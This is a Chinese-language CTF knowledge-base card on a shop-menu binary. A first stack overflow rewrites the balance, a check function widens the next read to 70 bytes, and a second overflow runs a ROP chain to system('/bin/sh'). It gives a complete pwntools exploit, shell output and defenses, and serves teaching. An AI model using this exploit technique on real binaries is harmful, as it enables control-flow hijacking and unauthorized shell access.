---
id: binary-pwn-stack-shop-balance-check-length-double-read-rop
title: 购买流程两段栈溢出：首次 read 溢出改余额并保留 bss 校验串，check 将下一次 read 长度改为 70 后二次溢出 ROP
type: scenario
domain: binary
path: binary/pwn/stack
technique: shop-balance-overwrite-check-read-length-double-overflow-rop
tags:
- pwn
- stack
- rop
- ret2plt
- variable-overwrite
- double-read
- ctf
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1172
  verified_at: '2026-12-13T16:47:03+08:00'
  notes: 已对照原文全文与图24/25/26核对：首段 read(0,buf,0x3D)+strncpy(dest,src,3) 与 payload a*0x34+pwn+p32 余额覆盖一致；check(a1,a2) 条件 a1[0]==2&&a1[1]==1 时 *a2=70 与伪代码图一致；买两次a一次b后买c触发 read(0,buf,70)，二次载荷 0x18+pop rdi+binsh+ret+system 与原文 exp 一致；图26 远程 shell ls/cat flag 成功。exp 菜单交互按原文语义整理并已标注未复跑；固定地址说明非 PIE 无 canary。同文其余题目按既有卡/dedup 跳过复核成立（.htaccess+php filter、SUID tac、flask session 爆破、jinja 无字母 SSTI、LCG nextprime RSA 均有同链已验证卡）。
url: /docs/binary/pwn/stack/binary-pwn-stack-shop-balance-check-length-double-read-rop/
draft: false
kb_aliases:
- 两段栈溢出
- 余额变量覆盖
- check 改写 read 长度
- bss 校验串保留
- 二次溢出 ROP
- 购买逻辑栈溢出
---

## 一句话结论

程序的首次 `read(0, buf, 0x3D)` 可溢出到栈上相邻的余额变量与一个由 bss 字符串参与校验的区域：构造 `0x34` 填充 + `"pwn\0"` + `p32(999999999)` 既保留校验串又把余额改成大数；随后购买两次 a、一次 b 使 `check(a1,&len)` 在 `a1[0]==2 && a1[1]==1` 时把下一次 read 长度写成 70；再买 c 触发 `read(0,buf,70)` 的第二次栈溢出，用 `pop rdi; /bin/sh; ret; system@plt` 拿 shell。

## 原理

- **首次溢出只改数据变量**：初始读入长度为 `0x3D`，缓冲区之后依次是 3 字节校验标记（bss 中的 `"pwn"` 被 `strncpy(dest, src, 3)` 参与比较）和 4 字节余额 `v8`。payload `b"a"*0x34 + b"pwn" + b"\x00" + p32(999999999) + b"\x00"` 恰好 `0x3D` 字节：把标记保持为 `"pwn"` 防止后续校验失败，同时把余额改为 999999999，从而买得起所有商品。
- **业务函数改写 read 长度**：`check(a1, a2)` 的伪代码为 `if (a1[0]==2 && a1[1]==1) { *a2 = 70; }`（a2 是调用方传入的下一次 read 长度变量地址）。购买两次 a、一次 b 使购物计数数组满足该条件，read 长度被放宽到 70 字节，超过缓冲区到返回地址的距离。
- **第二次溢出**：购买 c 后程序把 `"/bin/sh"` 写到固定 bss 地址（exp 中 `magic=0x601840`）并执行 `read(0, buf, 70)`；用 `0x18` 填充覆盖到保存的返回地址，接 `pop rdi; ret`、`/bin/sh` 地址、对齐用 `ret`、`system@plt`，即可 `system("/bin/sh")`。
- **为什么成立**：read 长度与业务状态（购物数组）耦合，攻击者先用一次“数据变量级”溢出篡改业务状态，再借业务逻辑合法地把长度改大，完成控制流劫持；两段之间程序仍按正常流程运行，不会提前崩溃。
- **环境**：exp 使用固定地址（`0x400f13` pop rdi、`0x601840` /bin/sh、`0x4006f6` ret、`system@plt`），说明目标为非 PIE 且未开启 canary 的 64 位 ELF；原文在远程环境成功执行 `ls`/`cat flag`。

## 触发条件

- 64 位菜单/购买类程序，初始 `read` 长度恰好覆盖缓冲区后的校验标记与余额变量。
- 后续有 `check` 类函数可根据购物数组改写下一次 read 的长度，且长度可超过缓冲区到返回地址的距离。
- 程序保留把 `"/bin/sh"` 写入固定地址的购买项（或可用其它可控字符串地址）。
- 二进制非 PIE / 地址可预测，存在 `system@plt` 与 `pop rdi` gadget；无 canary 或未被触发。

## 利用步骤

1. 逆向后确定布局：缓冲区到校验标记 `0x34`、标记 3 字节、余额变量紧随其后、初始 read 长度 `0x3D`；第二次 read 缓冲区到返回地址 `0x18`。
2. 发送首段 payload：`b"a"*0x34 + b"pwn\0" + p32(999999999) + b"\0"`，把余额改为大数并保持校验串。
3. 按菜单购买两次 `a`、一次 `b`，使 `check` 把下一次 read 长度改为 70。
4. 购买 `c`：程序写入 `"/bin/sh"` 并触发 70 字节 read。
5. 发送第二段 payload：`b"a"*0x18 + p64(pop_rdi) + p64(binsh) + p64(ret) + p64(system@plt)`，进入 shell 后执行 `cat flag`。

## PoC

原文 exp（已按语义整理换行；偏移以目标二进制为准）：

```python
from pwn import *
context.log_level = 'debug'
io = remote("target", 13312)
elf = ELF('./pwn')
system = elf.plt['system']
pop_rdi = 0x400f13
binsh = 0x601840        # 购买 c 后写入 "/bin/sh" 的 bss 地址
ret = 0x4006f6          # 栈对齐

# 第一段：溢出改余额，保留 "pwn" 校验串
io.recv()
io.sendline(b'a' * 0x34 + b'pwn' + b'\x00' + p32(999999999) + b'\x00')

# 购买 a 两次、b 一次，使 check 将 read 长度改为 70
io.recv(); io.sendline(b'a'); io.sendline(b'1')
io.recv(); io.sendline(b'a'); io.sendline(b'1')
io.recv(); io.sendline(b'b'); io.sendline(b'1')

# 购买 c 触发 read(0, buf, 70)
io.recv(); io.sendline(b'c')

# 第二段：ROP system("/bin/sh")
payload = b'a' * 0x18 + p64(pop_rdi) + p64(binsh) + p64(ret) + p64(system)
io.sendline(payload)
io.interactive()
```

```text
$ ls
bin  dev  flag  lib  lib32  lib64  pwn
$ cat flag
flag{...}
```

原文在远程环境取得 shell 并读出 flag；本文未复跑，exp 中的菜单交互次数按原文语义整理，实际需按目标菜单调整。

## 变体与关联

- **偏移变体**：若首段 read 长度不能直接覆盖余额，可先泄漏/调参，或利用堆菜单中的其它写操作修改余额；核心是找到“数据变量级溢出”。
- **长度控制变体**：`check` 也可通过全局计数器、道具数量等其它业务函数触发；只要能把下一次 read 长度改大即可。
- **控制流变体**：若无 `/bin/sh` 固定地址，可改用 one_gadget、泄漏 libc 后 ret2libc，或先泄露 PIE 基址再计算 gadget。
- **关联**：[[binary-pwn-stack-snprintf-return-length-read-overflow]]（返回值控制 read 长度的另一种写 read 长度路径）、[[binary-pwn-stack-ret2shellcode-rwx-bss-strncpy-self-copy]]（strncpy/自拷贝相关栈利用）。

## 检测与防御

- **代码**：read 长度必须为编译期常量或严格校验过的值，不能与用户可控业务状态（购物数组等）间接耦合；对 `read` 返回值与实际长度做检查。
- **编译加固**：开启 canary、PIE、Full RELRO，使返回地址劫持与固定地址 ROP 失效；使用 `_FORTIFY_SOURCE`。
- **逻辑**：余额/计数器等关键变量与输入缓冲区不在同一栈帧，或使用结构体隔离；校验串使用常量比较而非可写可覆盖的全局变量。
- **检测**：CTF 环境外，监控异常的多次短 read 与随后崩溃；审计存在 `check(...,&len)` 这类把长度指针传入业务函数的代码。
